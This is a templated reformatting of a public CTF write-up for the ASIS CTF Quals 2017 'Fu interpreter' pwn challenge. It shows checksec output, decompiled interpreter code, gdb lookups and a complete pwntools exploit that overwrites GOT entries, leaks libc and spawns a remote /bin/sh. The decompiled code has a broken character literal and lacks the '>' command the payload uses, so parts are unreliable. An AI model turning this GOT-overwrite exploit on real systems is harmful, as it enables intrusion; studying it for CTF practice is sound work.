# Fu interpreter (pwn-101)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-21BE8CC49EA5F3EB`
> Repository: ByteBandits/writeups
> Original path: asis-ctf-quals-2017/pwn/fu-interpreter/sudhackar/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/asis-ctf-quals-2017/pwn/fu-interpreter/sudhackar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Asis CTF Quals 2017
**Difficulty:** 

## Description

Public asis ctf quals 2017 write-up for Fu interpreter (pwn-101).

## Concept

Reproduce the documented solution for Fu interpreter (pwn-101) and recover the flag.

## Objective

Reproduce the documented solution for Fu interpreter (pwn-101) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 0/3 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, checksec, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file fulang_e62955ff8cc20de534a29321b80fa246ddf9763f
fulang_e62955ff8cc20de534a29321b80fa246ddf9763f: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=746b0bdb7782ec102b56e6b27507d264920be051, not stripped
checksec ./fulang_e62955ff8cc20de534a29321b80fa246ddf9763f
[*] '/tmp/fulang_e62955ff8cc20de534a29321b80fa246ddf9763f'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
int fu_interpreter(char a1, char a2)
{
  _BYTE *v2; // ebx@13
  char v3; // dl@15
  signed int result; // eax@20

  if ( a1 == ':' )
  {
    if ( a2 == '' )
      ++fu;
    if ( a2 == '+' )
      ++*(_BYTE *)fu;
    if ( a2 == '-' )
      --*(_BYTE *)fu;
    if ( a2 == ':' )
      putchar(*(_BYTE *)fu);
    if ( a2 == '.' )
    {
      v2 = (_BYTE *)fu;
      *v2 = getchar();
    }
    if ( a2 == '_' )
    {
      v3 = (*(_BYTE *)fu)++;
      *(_BYTE *)fu ^= v3;
    }
    if ( a2 == '(' )
      puts("Not implemented yet!");
    if ( a2 == ')' )
      puts("Not implemented yet!");
    result = 1;
  }
  else
  {
    result = 0;
  }
  return result;
}

int main(int argc, const char **argv, const char **envp)
{
  int v4; // edi@6
  signed __int32 i; // [sp+10h] [bp-DCh]@1
  signed __int32 v6; // [sp+14h] [bp-D8h]@1
  char s[4]; // [sp+18h] [bp-D4h]@1
  char v8; // [sp+1Ch] [bp-D0h]@1
  int v9; // [sp+E0h] [bp-Ch]@1
  int *v10; // [sp+E8h] [bp-4h]@1

  fu = (int)&data;
  setvbuf(stdout, 0, 2, 0);
  setvbuf(stdin, 0, 2, 0);
  printf("%s", "[Fulang service]\nEnter your code:");
  fgets(s, 150, stdin);
  v6 = strlen(s);
  for ( i = 0; i < v6; i += 2 )
  {
    if ( !fu_interpreter(s[i], s[i + 1]) )
    {
      puts("Incorrect syntax, RTFM!");
      break;
    }
  }
  return 0;
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
gdb -q ./fulang_e62955ff8cc20de534a29321b80fa246ddf9763f
Loaded 105 commands.  Type pwndbg [filter] for a list.
Reading symbols from ./fulang_e62955ff8cc20de534a29321b80fa246ddf9763f...(no debugging symbols found)...done.
pwndbg> p/x &fu
$1 = 0x804a060
pwndbg> p/x &data
$2 = 0x804a080
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
from pwn import *

context(arch='i386', os='linux', log_level='info')
local = len(sys.argv) == 1
main = 0x80486de

if not local:
	s=remote('{target_ip}',4001)
	__libc_start_main_base = 0x18540
	system_base = 0x3a940
else:
	s=process('./fulang_e62955ff8cc20de534a29321b80fa246ddf9763f')
	#gdb.attach(s)
	raw_input()
	print hex(u32(s.leak(0x804a020,4)))
	print s.libs()
	__libc_start_main_base = 0x19970
	system_base = 0x3e3e0
p = ":(::.:>:.:>:.:>:::>:::>:::>:::>:::>:::>:::>::"
p += ":"*(146-(len(p)))
p += "??" #force puts() to restart main()
s.recvline()
s.send(p)
s.send(":\x1c"+p32(main)) # patch GOT['puts'] to main
s.recvline()
s.recv(4) #leak strlen
__libc_start_main_leak = u32(s.recv(4)) # leak __libc_start_main
libc_base = __libc_start_main_leak - __libc_start_main_base
system = libc_base + system_base
print "leak",hex(__libc_start_main_leak), hex(system)
time.sleep(2)
p = "::.:>:.:>:.:>"
p += ":"*(146-(len(p)))
p += "??" #force puts() to restart main()
s.recvline()
s.send(p)

s.send(":\x21"+p32(system)) #patch GOT['strlen'] to system
s.sendline("/bin/sh")
s.interactive()
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `asis-ctf-quals-2017/pwn/fu-interpreter/sudhackar/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/asis-ctf-quals-2017/pwn/fu-interpreter/sudhackar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
